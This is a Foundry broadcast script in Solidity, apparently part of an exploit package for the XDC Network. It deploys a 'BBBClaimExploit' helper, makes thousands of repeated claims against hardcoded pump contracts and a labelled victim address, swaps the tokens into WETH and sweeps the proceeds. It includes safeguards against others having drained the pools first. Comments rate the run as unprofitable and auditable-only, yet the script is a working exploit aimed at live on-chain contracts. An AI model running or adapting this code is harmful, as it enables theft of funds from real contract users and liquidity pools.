// SPDX-License-Identifier: MIT
pragma solidity 0.8.23;

import {BBBClaimExploit} from "../src/BBBClaimExploit.sol";

interface Vm {
    function envUint(string calldata name) external view returns (uint256);
    function addr(uint256 privateKey) external view returns (address);
    function startBroadcast(uint256 privateKey) external;
    function stopBroadcast() external;
}
interface IERC20View {
    function balanceOf(address) external view returns (uint256);
}
interface IPairView {
    function getReserves() external view returns (uint112, uint112, uint32);
    function token0() external view returns (address);
    function token1() external view returns (address);
}

/// @notice Guarded Foundry broadcast script for EX-112 (XDC Network, chain id 50).
/// @dev Reads PRIVATE_KEY from env; run WITHOUT --broadcast for dry-run simulation. Never stores/echoes keys.
///      VERDICT IS NO-GO (max on-chain net ~0.089 USD, absolute pair-WETH ceiling ~3.06 USD < 5 USD;
///      bridge minimum 12.8 XDC > max profit). This package is reproducible/auditable only.
contract Execute {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));

    uint256 constant CHAIN_ID = 50;
    address constant PUMP = 0x2E24BFdE1EEDa0F1EA3E57Ba7Ff10ac6516ab5Ec;
    address constant WETH = 0x951857744785E80e2De051c32EE7b25f9c458C42;
    address constant SHIFU = 0x8a731E5cED8B35E9106630989D98Cc08C5BB9768;
    address constant SHIFU_PAIR = 0x70C0d7A6493C4510039932EC28A5a3934B65BeCA;
    address constant VICTIM_SHIFU = 0x4A559132f7105fF9DA5dD199cEc6Ed9402F2B358;

    address constant BTST = 0x63549246B9893850d3cED4050B8242796d725018;
    address constant BTST_PAIR = 0x36882f8fB918e4Fc98153bec7e323A4a8032c322;

    address constant TEST2_PUMP = 0x19Ba186Ae80897b9565109DdAE8D58EF26A88Ff5;
    address constant TEST2_TOKEN = 0x7a1F34ACC9e045f06157Dc1F8164C3c0972EBEe9;
    address constant TEST2_PAIR = 0xE31Caa1a584f17E02dff455fFCEE1d4743801A99;

    address constant FB_PUMP = 0x3ff5ed2b7352d57790cbfE312C80cC5f97Daf103;
    address constant FB_TOKEN = 0x4998AaE2d70f4e9288089EaD8062D1B67CbB9cd8;
    address constant FB_PAIR = 0x34569eD49F8e1995ad119321aaabA01154cA74f2;

    address constant GP_PUMP = 0x5F3FdF68f68d10b5B83670A061cd34d9EdfE75CD;
    address constant GP_TOKEN = 0x177467a2269844A20B62D252aa8995aEf42a37D6;
    address constant GP_PAIR = 0xbe57E3817b54f7967151cAb2bf44DC8d3D9bDA3c;

    address constant GC_PUMP = 0xB15179b1D4B1dd2Ce5C93ea2CA7E54b1c716E0Bc;
    address constant GC_TOKEN = 0x19087969e88d144eDf63F70fE6eAF20c651b3959;
    address constant GC_PAIR = 0x5724A29f336E97BB8Ccf766f812c06d89e031B1d;

    address constant FOUNDATION = 0x2475Dcd4Fe333bE814Ef7C8f8CE8A1E9B5FcDEA0;

    bytes32 constant PUMP_CODEHASH = 0x5F8a24a4994B1A888df8043057db7A9c5489f91df760a97bc64bc31607de816f;
    bytes32 constant PAIR_CODEHASH = 0x656e6e4860FB27346D7589830F68167a8dcd1504b4ee56b8d88b5b8d3d1d1f93;
    uint256 constant MIN_XDC_GAS = 11 ether; // full optimized sequence ≈10.73 XDC at 13.5 gwei

    // Live measured claimAmt values at fresh pin 110708549
    uint256 constant C_SHIFU = 153712057549386603473318;
    uint256 constant C_TEST2 = 98133079569978187650;
    uint256 constant C_FB = 110646087939006395645;
    uint256 constant C_GP = 99460852223078094058;
    uint256 constant C_GC_TRUE = 2436790879465413304450;

    function _expectedOut(uint256 amountIn, address pair) internal view returns (uint256) {
        (uint112 r0, uint112 r1,) = IPairView(pair).getReserves();
        bool t0 = IPairView(pair).token0() == WETH;
        (uint256 wRes, uint256 tRes) = t0 ? (uint256(r0), uint256(r1)) : (uint256(r1), uint256(r0));
        uint256 a = amountIn * 997;
        return (a * wRes) / (tRes * 1000 + a);
    }

    function run() external {
        require(block.chainid == CHAIN_ID, "WRONG_CHAIN_ID_EXPECT_50");
        uint256 pk = vm.envUint("PRIVATE_KEY");
        address sender = vm.addr(pk);
        require(keccak256(PUMP.code) == PUMP_CODEHASH, "PUMP_CODE_CHANGED");
        require(keccak256(SHIFU_PAIR.code) == PAIR_CODEHASH, "SHIFU_PAIR_CODE_CHANGED");
        require(keccak256(BTST_PAIR.code) == PAIR_CODEHASH, "BTST_PAIR_CODE_CHANGED");
        require(sender.balance >= MIN_XDC_GAS, "INSUFFICIENT_XDC_GAS");

        // Abort if residual WETH reserves fell below recorded live baseline (someone else extracted).
        (uint112 s0, uint112 s1,) = IPairView(SHIFU_PAIR).getReserves();
        uint256 shifuW = IPairView(SHIFU_PAIR).token0() == WETH ? uint256(s0) : uint256(s1);
        require(shifuW >= 115632485297109724002, "SHIFU_PAIR_CHANGED");
        (uint112 t0r, uint112 t1r,) = IPairView(TEST2_PAIR).getReserves();
        uint256 test2W = IPairView(TEST2_PAIR).token0() == WETH ? uint256(t0r) : uint256(t1r);
        require(test2W >= 490546755237608585, "TEST2_PAIR_CHANGED");

        uint256 shifuClaims = 26921;
        uint256 shifuAmt = shifuClaims * C_SHIFU;
        uint256 minShifuOut = (_expectedOut(shifuAmt, SHIFU_PAIR) * 95) / 100;

        uint256 minTest2 = (_expectedOut(255 * C_TEST2, TEST2_PAIR) * 95) / 100;
        uint256 minFb = (_expectedOut(290 * C_FB, FB_PAIR) * 95) / 100;
        uint256 minGp = (_expectedOut(299 * C_GP, GP_PAIR) * 95) / 100;
        uint256 minGc = (_expectedOut(400 * C_GC_TRUE, GC_PAIR) * 95) / 100;

        vm.startBroadcast(pk);
        BBBClaimExploit helper = new BBBClaimExploit();
        // SHIFU optimum 26,921 claims split across 3 txs to respect 420M XDC block gas limit.
        helper.claimOnly(PUMP, 20, VICTIM_SHIFU, 9000);
        helper.claimOnly(PUMP, 20, VICTIM_SHIFU, 9000);
        helper.claimAndSwap(PUMP, 20, VICTIM_SHIFU, SHIFU, SHIFU_PAIR, 8921, minShifuOut);
        // Old-family optimum claims (FB uses the single-return getClaimAmt variant; claim selector identical).
        helper.claimAndSwap(TEST2_PUMP, 2, FOUNDATION, TEST2_TOKEN, TEST2_PAIR, 255, minTest2);
        helper.claimAndSwap(FB_PUMP, 1, FOUNDATION, FB_TOKEN, FB_PAIR, 290, minFb);
        helper.claimAndSwap(GP_PUMP, 1, FOUNDATION, GP_TOKEN, GP_PAIR, 299, minGp);
        helper.claimAndSwap(GC_PUMP, 1, FOUNDATION, GC_TOKEN, GC_PAIR, 400, minGc);
        helper.sweep();
        vm.stopBroadcast();
    }
}
